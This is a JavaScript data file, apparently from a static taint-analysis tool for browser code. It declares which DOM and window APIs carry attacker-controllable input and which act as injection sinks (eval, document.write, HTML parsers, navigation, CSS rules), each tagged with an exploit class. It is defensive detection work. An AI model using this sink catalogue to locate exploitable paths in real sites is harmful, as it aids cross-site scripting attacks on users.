// default-typedb.js — default TypeDB for the browser runtime.
//
// Pure data. Every source / sink / sanitizer / event-type
// decision the engine makes is expressed as a TypeDescriptor on
// a named type. The lookup helpers in `src/typedb.js` apply the
// same generic logic to every entry — there are no hardcoded
// name literals in the engine itself.
//
// Consumers who want to add, remove, or replace types can pass
// a custom `typeDB` via `analyze(input, { typeDB })`. The engine
// treats a custom DB identically to this preset.
//
// This DB was ported verbatim from the original single-file
// engine's `DEFAULT_TYPE_DB` block (~1500 lines of declarative
// data) with no behavioural changes. That DB is the source of
// truth for browser semantics; rewriting it risks losing DOM
// edge cases that took years to surface.
//
// Label vocabulary used below (sources and sink kinds):
//   sources: 'url', 'cookie', 'referrer', 'window.name', 'storage',
//            'network', 'postMessage', 'file', 'dragdrop',
//            'clipboard'
//   sinks:   'html', 'code', 'url', 'navigation', 'css', 'text'
//
// DOM identity (`domIdentity`)
// ---------------------------
// The DOM is a state channel: analyzed code writes
// `el.dataset.token = x` in one handler and reads it back in
// another. To follow that, the engine needs to know when two
// evaluations denote the SAME element. That is a per-API fact,
// so it lives here as data rather than in the engine:
//
//   domIdentity: 'arg:N'    — the call denotes a stable element
//                             keyed by the concrete value of
//                             argument N (`getElementById("out")`).
//                             A non-constant argument yields no
//                             identity.
//   domIdentity: 'singleton'— the property denotes one element
//                             per document (`document.body`).
//   domIdentity: 'derived'  — the property is a sub-object of its
//                             receiver (`el.dataset`), so its
//                             identity is the receiver's identity
//                             plus the property name. Requires the
//                             receiver to have an identity.
//
// Named accessors over that state are declared with
// `domStateRead` / `domStateWrite`, which name the argument
// holding the key and (for writes) the value:
//
//   domStateWrite: { nameArg: 0, valueArg: 1, prefix: 'attr:' }
//   domStateRead:  { nameArg: 0, prefix: 'attr:' }
//
// The `prefix` keeps namespaces apart, so `setAttribute("id", v)`
// cannot be confused with a write to the `id` property.
//
// Inheritance: every HTMLxElement extends HTMLElement which
// extends Element which extends EventTarget. String methods
// live on String. Event subtypes extend Event. Promise.then /
// .catch live on Promise. The chain gives each subtype access
// to its parent's props and methods automatically.

'use strict';

const { extendTypeDB } = require('./typedb.js');
const { ES_CORE_TYPEDB, SHARED_WEB_TYPEDB, ES_GLOBAL_PROPS } = require('./es-typedb.js');

const BROWSER_PATCH = {
  types: {
    // --- Browser event subtypes (EventTarget & Event live in es-typedb.js) ---
    // Event types whose source reads carry per-invocation
    // values get `sourceScope: 'call'`. Two `event.data` reads
    // in two different `message` handlers MUST receive distinct
    // SMT symbols — each postMessage delivery is independent.
    // Without this, Z3 would unsoundly correlate the two.
    MessageEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        data:   { source: 'postMessage', delivery: 'postMessage:data'   },
        origin: { source: 'postMessage', readType: 'String', delivery: 'postMessage:origin' },
      },
    },
    HashChangeEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        newURL: { source: 'url', readType: 'String', delivery: 'location-href' },
        oldURL: { source: 'url', readType: 'String', delivery: 'location-href' },
      },
    },
    PopStateEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        state: { source: 'url', delivery: 'history-state' },
      },
    },
    ErrorEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        message:  { source: 'network', delivery: 'network-response' },
        filename: { source: 'url',     delivery: 'location-href'     },
      },
    },
    StorageEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        newValue: { source: 'storage', delivery: 'localStorage' },
        oldValue: { source: 'storage', delivery: 'localStorage' },
        url:      { source: 'url',     delivery: 'location-href' },
      },
    },
    DataTransfer: {
      sourceScope: 'call',
      props: {
        files: { source: 'file', delivery: 'file-drop', readType: 'FileList' },
      },
      methods: {
        getData: { source: 'dragdrop', returnType: 'String', delivery: 'file-drop' },
      },
    },
    DragEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        dataTransfer: { readType: 'DataTransfer' },
      },
    },
    ClipboardData: {
      sourceScope: 'call',
      methods: {
        getData: { source: 'clipboard', returnType: 'String', delivery: 'clipboard-paste' },
      },
    },
    ClipboardEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        clipboardData: { readType: 'ClipboardData' },
      },
    },
    FileReader: {
      extends: 'EventTarget',
      sourceScope: 'call',
      props: {
        result:       { source: 'file',    delivery: 'file-drop'        },
        readyState:   { readType: 'Number'                              },
        error:        { readType: 'DOMException', nullable: true        },
        response:     { source: 'network', delivery: 'network-response' },
        responseText: { source: 'network', delivery: 'network-response' },
      },
      methods: {
        readAsDataURL:      { args: [{}] },
        readAsText:         { args: [{}, {}] },
        readAsArrayBuffer:  { args: [{}] },
        readAsBinaryString: { args: [{}] },
        abort:              {},
      },
    },
    ProgressEvent: {
      extends: 'Event',
      props: {
        target: { readType: 'FileReader' },
      },
    },

    // --- DOM structural types ---
    Location: {
      // Reading a bare Location binding — e.g. `document.body.
      // innerHTML = window.location` — produces a URL string via
      // the implicit toString() the consumer performs, so the
      // binding itself carries the `url` label. Matches the
      // legacy behaviour of the `'window.location': 'url'` and
      // `'location': …` entries that over-tagged intermediate
      // Location references.
      selfSource: 'url',
      props: {
        search:   { source: 'url', readType: 'String', delivery: 'location-search'   },
        hash:     { source: 'url', readType: 'String', delivery: 'location-fragment' },
        href:     { source: 'url', readType: 'String', sink: 'navigation', exploit: 'url-javascript-scheme', delivery: 'location-href' },
        pathname: { source: 'url', readType: 'String', delivery: 'location-pathname' },
        host:     { source: 'url', readType: 'String', delivery: 'location-href'     },
        hostname: { source: 'url', readType: 'String', delivery: 'location-href'     },
        origin:   { source: 'url', readType: 'String', delivery: 'location-href'     },
        port:     { source: 'url', readType: 'String', delivery: 'location-href'     },
        protocol: { source: 'url', readType: 'String', sink: 'navigation', exploit: 'url-javascript-scheme', delivery: 'location-href' },
      },
      methods: {
        assign:   { args: [{ sink: 'navigation', exploit: 'url-javascript-scheme' }] },
        replace:  { args: [{ sink: 'navigation', exploit: 'url-javascript-scheme' }] },
        reload:   {},
        toString: { source: 'url', returnType: 'String' },
      },
    },
    History: {
      props: {
        length:            { readType: 'Number' },
        scrollRestoration: { readType: 'String' },
        state:             {},
      },
      methods: {
        // The URL changes without a navigation: later `location.*` reads
        // in the same job are not the earlier value.
        pushState:    { invalidatesSource: ['url'] },
        replaceState: { invalidatesSource: ['url'] },
        back:         {},
        forward:      {},
        go:           {},
      },
    },
    NavigationHistoryEntry: {
      extends: 'EventTarget',
      props: {
        url:          { source: 'url', delivery: 'location-href', readType: 'String', nullable: true },
        id:           { readType: 'String' },
        key:          { readType: 'String' },
        index:        { readType: 'Number' },
        sameDocument: { readType: 'Boolean' },
      },
      methods: {
        getState: {},
      },
    },
    NavigationDestination: {
      extends: 'Object',
      props: {
        url:          { source: 'url', delivery: 'location-href', readType: 'String' },
        id:           { readType: 'String', nullable: true },
        key:          { readType: 'String', nullable: true },
        index:        { readType: 'Number' },
        sameDocument: { readType: 'Boolean' },
      },
      methods: {
        getState: {},
      },
    },
    NavigateEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        destination:     { readType: 'NavigationDestination' },
        navigationType:  { readType: 'String' },
        canIntercept:    { readType: 'Boolean' },
        userInitiated:   { readType: 'Boolean' },
        hashChange:      { readType: 'Boolean' },
        downloadRequest: { readType: 'String', nullable: true },
        formData:        { readType: 'FormData', nullable: true },
        info:            {},
        signal:          { readType: 'AbortSignal' },
      },
      methods: {
        intercept: { args: [{}] },
        scroll:    {},
      },
    },
    NavigationCurrentEntryChangeEvent: {
      extends: 'Event',
      sourceScope: 'call',
      props: {
        from:           { readType: 'NavigationHistoryEntry' },
        navigationType: { readType: 'String', nullable: true },
      },
    },
    Navigation: {
      extends: 'EventTarget',
      eventTypes: {
        navigate:           'NavigateEvent',
        currententrychange: 'NavigationCurrentEntryChangeEvent',
      },
      props: {
        currentEntry: { readType: 'NavigationHistoryEntry', nullable: true },
        canGoBack:    { readType: 'Boolean' },
        canGoForward: { readType: 'Boolean' },
      },
      methods: {
        navigate:           { args: [{ sink: 'navigation', exploit: 'url-javascript-scheme' }] },
        entries:            { returnType: 'Array', innerType: 'NavigationHistoryEntry' },
        back:               {},
        forward:            {},
        traverseTo:         {},
        reload:             {},
        updateCurrentEntry: {},
      },
    },
    Storage: {
      // Reading a bare `localStorage` / `sessionStorage`
      // binding directly yields the `storage` label — matches
      // the legacy TAINT_SOURCES entries for those roots.
      selfSource: 'storage',
      delivery: 'localStorage',
      methods: {
        getItem:    { source: 'storage', returnType: 'String', nullable: true, delivery: 'localStorage' },
        setItem:    { invalidatesSource: ['storage'] },
        removeItem: { invalidatesSource: ['storage'] },
        clear:      { invalidatesSource: ['storage'] },
        key:        { source: 'storage', returnType: 'String', nullable: true, delivery: 'localStorage' },
      },
    },
    SessionStorage: {
      extends: 'Storage',
      selfSource: 'storage',
      delivery: 'sessionStorage',
      methods: {
        getItem:    { source: 'storage', returnType: 'String', nullable: true, delivery: 'sessionStorage' },
        key:        { source: 'storage', returnType: 'String', nullable: true, delivery: 'sessionStorage' },
      },
    },
    UIEvent: {
      extends: 'Event',
      props: {
        view:   { readType: 'Window', nullable: true },
        detail: { readType: 'Number' },
        which:  { readType: 'Number' },
      },
    },
    MouseEvent: {
      extends: 'UIEvent',
      props: {
        screenX:       { readType: 'Number' },
        screenY:       { readType: 'Number' },
        clientX:       { readType: 'Number' },
        clientY:       { readType: 'Number' },
        pageX:         { readType: 'Number' },
        pageY:         { readType: 'Number' },
        offsetX:       { readType: 'Number' },
        offsetY:       { readType: 'Number' },
        movementX:     { readType: 'Number' },
        movementY:     { readType: 'Number' },
        button:        { readType: 'Number' },
        buttons:       { readType: 'Number' },
        ctrlKey:       { readType: 'Boolean' },
        shiftKey:      { readType: 'Boolean' },
        altKey:        { readType: 'Boolean' },
        metaKey:       { readType: 'Boolean' },
        relatedTarget: { readType: 'EventTarget', nullable: true },
      },
      methods: {
        getModifierState: { args: [{}], returnType: 'Boolean' },
      },
    },
    PointerEvent: {
      extends: 'MouseEvent',
      props: {
        pointerId:   { readType: 'Number' },
        width:       { readType: 'Number' },
        height:      { readType: 'Number' },
        pressure:    { readType: 'Number' },
        tiltX:       { readType: 'Number' },
        tiltY:       { readType: 'Number' },
        pointerType: { readType: 'String' },
        isPrimary:   { readType: 'Boolean' },
      },
    },
    WheelEvent: {
      extends: 'MouseEvent',
      props: {
        deltaX:    { readType: 'Number' },
        deltaY:    { readType: 'Number' },
        deltaZ:    { readType: 'Number' },
        deltaMode: { readType: 'Number' },
      },
    },
    KeyboardEvent: {
      extends: 'UIEvent',
      props: {
        key:         { readType: 'String' },
        code:        { readType: 'String' },
        location:    { readType: 'Number' },
        keyCode:     { readType: 'Number' },
        charCode:    { readType: 'Number' },
        ctrlKey:     { readType: 'Boolean' },
        shiftKey:    { readType: 'Boolean' },
        altKey:      { readType: 'Boolean' },
        metaKey:     { readType: 'Boolean' },
        repeat:      { readType: 'Boolean' },
        isComposing: { readType: 'Boolean' },
      },
      methods: {
        getModifierState: { args: [{}], returnType: 'Boolean' },
      },
    },
    InputEvent: {
      extends: 'UIEvent',
      props: {
        data:        { readType: 'String', nullable: true },
        inputType:   { readType: 'String' },
        isComposing: { readType: 'Boolean' },
      },
    },
    FocusEvent: {
      extends: 'UIEvent',
      props: {
        relatedTarget: { readType: 'EventTarget', nullable: true },
      },
    },
    TouchEvent: {
      extends: 'UIEvent',
      props: {
        ctrlKey:  { readType: 'Boolean' },
        shiftKey: { readType: 'Boolean' },
        altKey:   { readType: 'Boolean' },
        metaKey:  { readType: 'Boolean' },
      },
    },
    Document: {
      extends: 'Node',
      props: {
        URL:         { source: 'url',      readType: 'String', delivery: 'location-href'     },
        documentURI: { source: 'url',      readType: 'String', delivery: 'location-href'     },
        baseURI:     { source: 'url',      readType: 'String', delivery: 'location-href'     },
        cookie:      { source: 'cookie',   readType: 'String', delivery: 'cookie'            },
        referrer:    { source: 'referrer', readType: 'String', delivery: 'referrer'          },
        domain:      { source: 'referrer', readType: 'String', sink: 'origin' },
        title:       { readType: 'String' },
        readyState:  { readType: 'String' },
        characterSet:{ readType: 'String' },
        contentType: { readType: 'String' },
        compatMode:  { readType: 'String' },
        documentMode:{ readType: 'Number', nullable: true },
        dir:         { readType: 'String' },
        visibilityState: { readType: 'String' },
        hidden:      { readType: 'Boolean' },
        location:    { readType: 'Location', sink: 'navigation', exploit: 'url-javascript-scheme' },
        body:        { readType: 'HTMLElement', domIdentity: 'singleton' },
        documentElement: { readType: 'HTMLElement', domIdentity: 'singleton' },
        head:        { readType: 'HTMLElement', domIdentity: 'singleton' },
        activeElement: { readType: 'HTMLElement' },
        scrollingElement:  { readType: 'Element', nullable: true },
        fullscreenElement: { readType: 'Element', nullable: true },
        pointerLockElement:{ readType: 'Element', nullable: true },
        currentScript: { readType: 'HTMLScriptElement' },
        styleSheets:   { readType: 'StyleSheetList' },
        adoptedStyleSheets: { readType: 'StyleSheetList' },
        implementation: { readType: 'DOMImplementation' },
        forms:         { readType: 'HTMLCollection', innerType: 'HTMLFormElement' },
        links:         { readType: 'HTMLCollection', innerType: 'HTMLAnchorElement' },
        anchors:       { readType: 'HTMLCollection', innerType: 'HTMLAnchorElement' },
        scripts:       { readType: 'HTMLCollection', innerType: 'HTMLScriptElement' },
        images:        { readType: 'HTMLCollection', innerType: 'HTMLImageElement' },
        embeds:        { readType: 'HTMLCollection', innerType: 'HTMLEmbedElement' },
        plugins:       { readType: 'HTMLCollection', innerType: 'HTMLEmbedElement' },
        defaultView:   { readType: 'Window', nullable: true },
      },
      methods: {
        createElement: {
          returnType: { fromArg: 0, map: {}, default: 'HTMLElement' },
          effect: { kind: 'dom-element-create', tagArg: 0 },
        },
        createElementNS: {
          returnType: {
            fromArg: 1,
            map: {
              svg: 'SVGElement',
              g: 'SVGElement',
              path: 'SVGElement',
              rect: 'SVGElement',
              circle: 'SVGElement',
              ellipse: 'SVGElement',
              line: 'SVGElement',
              polygon: 'SVGElement',
              polyline: 'SVGElement',
              defs: 'SVGElement',
              symbol: 'SVGElement',
              clippath: 'SVGElement',
              clipPath: 'SVGElement',
              mask: 'SVGElement',
              pattern: 'SVGElement',
              filter: 'SVGElement',
              foreignobject: 'SVGElement',
              foreignObject: 'SVGElement',
              use: 'SVGUseElement',
              image: 'SVGImageElement',
              feimage: 'SVGFEImageElement',
              feImage: 'SVGFEImageElement',
            },
            default: 'HTMLElement',
          },
          effect: { kind: 'dom-element-create', tagArg: 1 },
        },
        createTextNode:    { args: [{}], returnType: 'Node', preservesLabelsFromArg: 0, smtOp: 'identityArg0', effect: { kind: 'dom-text-create', textArg: 0 } },
        createComment:     { args: [{}], returnType: 'Comment', preservesLabelsFromArg: 0 },
        createDocumentFragment: { returnType: 'DocumentFragment' },
        createRange:       { returnType: 'Range' },
        createEvent:       { args: [{}], returnType: 'Event' },
        getSelection:      { returnType: 'Selection', nullable: true },
        hasFocus:          { returnType: 'Boolean' },
        elementFromPoint:  { args: [{}, {}], returnType: 'Element', nullable: true },
        elementsFromPoint: { args: [{}, {}], returnType: 'Array' },
        createNodeIterator: { args: [{}, {}, {}], returnType: 'NodeIterator' },
        createTreeWalker:   { args: [{}, {}, {}], returnType: 'TreeWalker' },
        importNode:        { args: [{}, {}], returnType: 'Node' },
        adoptNode:         { args: [{}], returnType: 'Node' },
        getElementById:    { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        getElementsByTagName: { returnType: 'HTMLCollection' },
        getElementsByTagNameNS: { returnType: 'HTMLCollection' },
        getElementsByClassName: { returnType: 'HTMLCollection' },
        getElementsByName: { returnType: 'NodeList', innerType: 'HTMLElement' },
        querySelector:     { returnType: 'HTMLElement', nullable: true, domIdentity: 'arg:0' },
        querySelectorAll:  { returnType: 'NodeList' },
        parseHTMLUnsafe:   { args: [{ sink: 'html', exploit: 'html-innerHTML' }], returnType: 'Document' },
        execCommand: {
          args: [{
            sinkIfArgEquals: {
              arg: 2,
              values: {
                inserthtml: { sink: 'html', severity: 'high', exploit: 'html-innerHTML' },
              },
            },
          }, {}, {}],
        },
        // document.write / writeln: streaming parser DOES execute
        // script tags in the written chunk — different exec
        // context from innerHTML.
        write: {
          args: [{ sink: 'html', exploit: 'html-document-write' }],
          restSink: { sink: 'html', exploit: 'html-document-write' },
          effect: { kind: 'html-write', method: 'document.write', htmlArg: 0, newline: false, inlineHtml: true },
        },
        writeln: {
          args: [{ sink: 'html', exploit: 'html-document-write' }],
          restSink: { sink: 'html', exploit: 'html-document-write' },
          effect: { kind: 'html-write', method: 'document.writeln', htmlArg: 0, newline: true, inlineHtml: true },
        },
      },
    },
    CSSStyleSheet: {
      methods: {
        insertRule:  { args: [{ sink: 'css', severity: 'medium', exploit: 'css-injection' }, {}], effect: { kind: 'css-rule-write', cssTextArg: 0 } },
        addRule:     { args: [{}, { sink: 'css', severity: 'medium', exploit: 'css-injection' }, {}], effect: { kind: 'css-rule-write', cssTextArg: 1, declList: true } },
        replace:     { args: [{ sink: 'css', severity: 'medium', exploit: 'css-injection' }], returnType: 'Promise', innerType: 'CSSStyleSheet', effect: { kind: 'css-rule-write', cssTextArg: 0 } },
        replaceSync: { args: [{ sink: 'css', severity: 'medium', exploit: 'css-injection' }], effect: { kind: 'css-rule-write', cssTextArg: 0 } },
      },
    },
    GlobalCSSStyleSheetCtor: {
      construct: { returnType: 'CSSStyleSheet' },
    },
    StyleSheetList: {
      iteratesType: 'CSSStyleSheet',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item: { returnType: 'CSSStyleSheet' },
      },
    },
    DOMImplementation: {
      methods: {
        createHTMLDocument: { returnType: 'Document' },
        createDocument:     { returnType: 'Document' },
        createDocumentType: { returnType: 'Node' },
      },
    },
    NodeIterator: {
      props: {
        root:                       { readType: 'Node' },
        referenceNode:              { readType: 'Node' },
        whatToShow:                 { readType: 'Number' },
        pointerBeforeReferenceNode: { readType: 'Boolean' },
      },
      methods: {
        nextNode:     { returnType: 'Node', nullable: true },
        previousNode: { returnType: 'Node', nullable: true },
        detach:       {},
      },
    },
    TreeWalker: {
      props: {
        root:        { readType: 'Node' },
        currentNode: { readType: 'Node' },
        whatToShow:  { readType: 'Number' },
      },
      methods: {
        parentNode:      { returnType: 'Node', nullable: true },
        firstChild:      { returnType: 'Node', nullable: true },
        lastChild:       { returnType: 'Node', nullable: true },
        previousSibling: { returnType: 'Node', nullable: true },
        nextSibling:     { returnType: 'Node', nullable: true },
        previousNode:    { returnType: 'Node', nullable: true },
        nextNode:        { returnType: 'Node', nullable: true },
      },
    },
    Attr: {
      extends: 'Node',
      props: {
        name:         { readType: 'String' },
        localName:    { readType: 'String' },
        prefix:       { readType: 'String', nullable: true },
        namespaceURI: { readType: 'String', nullable: true },
        value:        { readType: 'String' },
        ownerElement: { readType: 'Element', nullable: true },
        specified:    { readType: 'Boolean' },
      },
    },
    NamedNodeMap: {
      iteratesType: 'Attr',
      props: {
        length: { readType: 'Number' },
      },
      methods: {
        item:              { args: [{}], returnType: 'Attr', nullable: true },
        getNamedItem:      { args: [{}], returnType: 'Attr', nullable: true },
        getNamedItemNS:    { args: [{}, {}], returnType: 'Attr', nullable: true },
        setNamedItem:      { args: [{}], returnType: 'Attr', nullable: true },
        setNamedItemNS:    { args: [{}, {}], returnType: 'Attr', nullable: true },
        removeNamedItem:   { args: [{}], returnType: 'Attr' },
        removeNamedItemNS: { args: [{}, {}], returnType: 'Attr' },
      },
    },
    GlobalDocumentCtor: {
      builtinName: 'Document',
      prototypeName: 'Document',
      methods: {
        parseHTMLUnsafe: { args: [{ sink: 'html', exploit: 'html-innerHTML' }], returnType: 'Document' },
      },
    },
    Selection: {
      extends: 'Object',
      props: {
        anchorNode:  { readType: 'Node', nullable: true },
        anchorOffset:{ readType: 'Number' },
        focusNode:   { readType: 'Node', nullable: true },
        focusOffset: { readType: 'Number' },
        isCollapsed: { readType: 'Boolean' },
        rangeCount:  { readType: 'Number' },
        type:        { readType: 'String' },
      },
      methods: {
        getRangeAt:        { args: [{}], returnType: 'Range' },
        addRange:          { args: [{}] },
        removeRange:       { args: [{}] },
        removeAllRanges:   {},
        empty:             {},
        collapse:          { args: [{}, {}] },
        collapseToStart:   {},
        collapseToEnd:     {},
        extend:            { args: [{}, {}] },
        setBaseAndExtent:  { args: [{}, {}, {}, {}] },
        selectAllChildren: { args: [{}] },
        containsNode:      { args: [{}, {}], returnType: 'Boolean' },
        toString:          { returnType: 'String' },
      },
    },
    Range: {
      extends: 'Object',
      props: {
        startContainer:          { readType: 'Node' },
        startOffset:             { readType: 'Number' },
        endContainer:            { readType: 'Node' },
        endOffset:               { readType: 'Number' },
        collapsed:               { readType: 'Boolean' },
        commonAncestorContainer: { readType: 'Node' },
      },
      methods: {
        createContextualFragment: {
          args: [{ sink: 'html', exploit: 'html-innerHTML' }],
          returnType: 'DocumentFragment',
          effect: { kind: 'html-write', method: 'createContextualFragment', htmlArg: 0, inlineHtml: false },
        },
        setStart:              { args: [{}, {}] },
        setEnd:                { args: [{}, {}] },
        setStartBefore:        { args: [{}] },
        setStartAfter:         { args: [{}] },
        setEndBefore:          { args: [{}] },
        setEndAfter:           { args: [{}] },
        collapse:              { args: [{}] },
        selectNode:            { args: [{}] },
        selectNodeContents:    { args: [{}] },
        compareBoundaryPoints: { args: [{}, {}], returnType: 'Number' },
        deleteContents:        {},
        extractContents:       { returnType: 'DocumentFragment' },
        cloneContents:         { returnType: 'DocumentFragment' },
        insertNode:            { args: [{}] },
        surroundContents:      { args: [{}] },
        cloneRange:            { returnType: 'Range' },
        detach:                {},
        getBoundingClientRect: { returnType: 'DOMRect' },
        getClientRects:        { returnType: 'Array' },
        toString:              { returnType: 'String' },
      },
    },
    DOMRect: {
      props: {
        x:      { readType: 'Number' },
        y:      { readType: 'Number' },
        width:  { readType: 'Number' },
        height: { readType: 'Number' },
        top:    { readType: 'Number' },
        right:  { readType: 'Number' },
        bottom: { readType: 'Number' },
        left:   { readType: 'Number' },
      },
      methods: {
        toJSON: { returnType: 'Object' },
      },
    },
    Performance: {
      extends: 'EventTarget',
      props: {
        timeOrigin: { readType: 'Number' },
      },
      methods: {
        now:           { returnType: 'Number' },
        mark:          { args: [{}, {}] },
        measure:       { args: [{}, {}, {}] },
        clearMarks:    { args: [{}] },
        clearMeasures: { args: [{}] },
      },
    },
    MutationObserver: {
      extends: 'Object',
      methods: {
        observe:     { args: [{}, {}] },
        disconnect:  {},
        takeRecords: { returnType: 'Array' },
      },
    },
    GlobalMutationObserverCtor: {
      builtinName: 'MutationObserver',
      construct: { returnType: 'MutationObserver', callbackArgs: [0] },
    },
    // WHATWG HTML §4.13.4 CustomElementRegistry (`window.customElements`).
    CustomElementRegistry: {
      extends: 'Object',
      methods: {
        define:      { returnType: null, customElementDefine: true },
        get:         { returnType: 'Function' },
        getName:     { returnType: 'String', nullable: true },
        whenDefined: { returnType: 'Promise', innerType: 'Function' },
        upgrade:     { returnType: null },
      },
    },
    GlobalCustomElementRegistryCtor: {
      builtinName: 'CustomElementRegistry',
      prototypeName: 'CustomElementRegistry',
    },
    DOMParser: {
      methods: {
        parseFromString: { args: [{ sink: 'html', exploit: 'html-innerHTML' }, {}], returnType: 'Document' },
      },
    },
    GlobalDOMParserCtor: {
      construct: { returnType: 'DOMParser' },
    },
    Clipboard: {
      methods: {
        readText: { returnType: 'Promise', innerType: 'String', source: 'clipboard', delivery: 'clipboard-paste' },
        read:     { returnType: 'Promise', source: 'clipboard', delivery: 'clipboard-paste' },
        writeText: { args: [{}], returnType: 'Promise' },
      },
    },
    Navigator: {
      props: {
        userAgent:      { readType: 'String' },
        language:       { readType: 'String' },
        languages:      { readType: 'Array' },
        platform:       { readType: 'String' },
        vendor:         { readType: 'String' },
        onLine:         { readType: 'Boolean' },
        cookieEnabled:  { readType: 'Boolean' },
        maxTouchPoints: { readType: 'Number' },
        serviceWorker:  { readType: 'ServiceWorkerContainer' },
        clipboard:      { readType: 'Clipboard' },
      },
      methods: {
        sendBeacon: {
          args: [{}, {}],
          effect: { kind: 'network-request', transport: 'Beacon', urlArg: 0, bodyArg: 1 },
        },
      },
    },
    ServiceWorkerContainer: {
      extends: 'EventTarget',
      methods: {
        register: {
          args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }, {}],
          returnType: 'Promise',
          effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
        },
      },
    },
    GlobalGetComputedStyle: { call: { args: [{}, {}], returnType: 'CSSStyleDeclaration' } },
    GlobalGetSelection:     { call: { returnType: 'Selection', nullable: true } },
    GlobalMatchMedia:       { call: { args: [{}], returnType: 'Object' } },
    GlobalReportError:      { call: { args: [{}] } },
    Window: {
      extends: 'EventTarget',
      props: Object.assign({}, ES_GLOBAL_PROPS, {
        location:       { readType: 'Location', sink: 'navigation', exploit: 'url-javascript-scheme' },
        origin:         { source: 'url', readType: 'String', delivery: 'location-href' },
        name:           { source: 'window.name', readType: 'String', delivery: 'window-name' },
        document:       { readType: 'Document' },
        navigator:      { readType: 'Navigator' },
        history:        { readType: 'History' },
        navigation:     { readType: 'Navigation' },
        performance:    { readType: 'Performance' },
        trustedTypes:   { readType: 'TrustedTypePolicyFactory' },
        localStorage:   { readType: 'Storage' },
        sessionStorage: { readType: 'SessionStorage' },
        cookieStore:    { readType: 'CookieStore' },
        innerWidth:     { readType: 'Number' },
        innerHeight:    { readType: 'Number' },
        outerWidth:     { readType: 'Number' },
        outerHeight:    { readType: 'Number' },
        scrollX:        { readType: 'Number' },
        scrollY:        { readType: 'Number' },
        pageXOffset:    { readType: 'Number' },
        pageYOffset:    { readType: 'Number' },
        devicePixelRatio: { readType: 'Number' },
        closed:         { readType: 'Boolean' },
        top:            { readType: 'Window' },
        parent:         { readType: 'Window' },
        opener:         { readType: 'Window' },
        self:           { readType: 'Window' },
        frames:         { readType: 'Window' },
        globalThis:     { readType: 'Window' },
        fetch:          { readType: 'GlobalFetch' },
        Request:        { readType: 'GlobalRequestCtor' },
        Response:       { readType: 'GlobalResponseCtor' },
        Headers:        { readType: 'GlobalHeadersCtor' },
        FormData:       { readType: 'GlobalFormDataCtor' },
        URL:            { readType: 'GlobalURLCtor' },
        URLSearchParams:{ readType: 'GlobalURLSearchParamsCtor' },
        URLPattern:     { readType: 'GlobalURLPatternCtor' },
        Blob:           { readType: 'GlobalBlobCtor' },
        File:           { readType: 'GlobalFileCtor' },
        WebSocket:      { readType: 'GlobalWebSocketCtor' },
        EventSource:    { readType: 'GlobalEventSourceCtor' },
        WebTransport:   { readType: 'GlobalWebTransportCtor' },
        Worker:         { readType: 'GlobalWorkerCtor' },
        SharedWorker:   { readType: 'GlobalSharedWorkerCtor' },
        XMLHttpRequest: { readType: 'GlobalXMLHttpRequestCtor' },
        DOMParser:      { readType: 'GlobalDOMParserCtor' },
        CSSStyleSheet:  { readType: 'GlobalCSSStyleSheetCtor' },
        CSS:            { readType: 'GlobalCSS' },
        FontFace:       { readType: 'GlobalFontFaceCtor' },
        Image:          { readType: 'GlobalImageCtor' },
        Audio:          { readType: 'GlobalAudioCtor' },
        AudioContext:        { readType: 'GlobalAudioContextCtor' },
        OfflineAudioContext: { readType: 'GlobalAudioContextCtor' },
        webkitAudioContext:  { readType: 'GlobalAudioContextCtor' },
        MutationObserver:    { readType: 'GlobalMutationObserverCtor' },
        customElements:      { readType: 'CustomElementRegistry', domIdentity: 'singleton' },
        CustomElementRegistry: { readType: 'GlobalCustomElementRegistryCtor' },
        Window:              { readType: 'GlobalWindowCtor' },
        Document:            { readType: 'GlobalDocumentCtor' },
        DocumentFragment:    { readType: 'GlobalDocumentFragmentCtor' },
        ShadowRoot:          { readType: 'GlobalShadowRootCtor' },
        Node:                { readType: 'GlobalNodeCtor' },
        CharacterData:       { readType: 'GlobalCharacterDataCtor' },
        Text:                { readType: 'GlobalTextCtor' },
        Comment:             { readType: 'GlobalCommentCtor' },
        Element:             { readType: 'GlobalElementCtor' },
        HTMLElement:         { readType: 'GlobalHTMLElementCtor' },
        HTMLIFrameElement:   { readType: 'GlobalHTMLIFrameElementCtor' },
        HTMLCanvasElement:   { readType: 'GlobalHTMLCanvasElementCtor' },
        HTMLScriptElement:   { readType: 'GlobalHTMLScriptElementCtor' },
        HTMLAnchorElement:   { readType: 'GlobalHTMLAnchorElementCtor' },
        HTMLImageElement:    { readType: 'GlobalHTMLImageElementCtor' },
        HTMLInputElement:    { readType: 'GlobalHTMLInputElementCtor' },
        HTMLTextAreaElement: { readType: 'GlobalHTMLTextAreaElementCtor' },
        HTMLSelectElement:   { readType: 'GlobalHTMLSelectElementCtor' },
        HTMLOptionElement:   { readType: 'GlobalHTMLOptionElementCtor' },
        Function:       { readType: 'GlobalFunctionCtor' },
        btoa:           { readType: 'GlobalBtoa' },
        atob:           { readType: 'GlobalAtob' },
        encodeURIComponent: { readType: 'GlobalEncodeURIComponent' },
        decodeURIComponent: { readType: 'GlobalDecodeURIComponent' },
        encodeURI:      { readType: 'GlobalEncodeURI' },
        decodeURI:      { readType: 'GlobalDecodeURI' },
        escape:         { readType: 'GlobalEscape' },
        unescape:       { readType: 'GlobalUnescape' },
      }),
      methods: {
        eval: {
          args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
          effect: { kind: 'code-eval', form: 'eval', codeArg: 0 },
        },
        Function: {
          args: [{ sink: 'code', severity: 'high', exploit: 'js-expression' }],
          restSink: { sink: 'code', severity: 'high', exploit: 'js-expression' },
          effect: { kind: 'code-eval', form: 'function-ctor' },
        },
        open: { args: [{ sink: 'navigation', severity: 'medium', exploit: 'url-javascript-scheme' }], returnType: 'Window' },
        postMessage: {},
        importScripts: {
          args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
